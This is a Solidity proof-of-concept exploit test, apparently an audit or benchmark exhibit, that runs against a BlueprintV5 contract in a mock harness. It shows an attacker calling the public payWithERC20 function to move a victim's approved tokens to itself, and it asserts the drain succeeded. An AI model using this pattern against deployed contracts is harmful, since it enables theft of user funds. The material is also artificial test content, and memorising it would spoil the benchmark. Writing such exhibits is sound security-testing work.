// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        uint256 cost = 100e18;
        uint256 allowance = 1_000e18;

        // Normal admin configuration: enable payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Victim funds wallet and approves BlueprintV5 for legitimate agent creation.
        mockToken.mint(victim, allowance);
        vm.prank(victim);
        mockToken.approve(address(blueprint), allowance);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker abuses the public payment primitive, redirecting victim funds to itself.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), cost, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        require(attackerAfter - attackerBefore == cost, "attacker did not receive drained funds");
        require(victimBefore - victimAfter == cost, "victim did not lose funds");

        _impact("victim_loss", victimBefore - victimAfter);
        _impact("attacker_gain", attackerAfter - attackerBefore);
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
    }
}
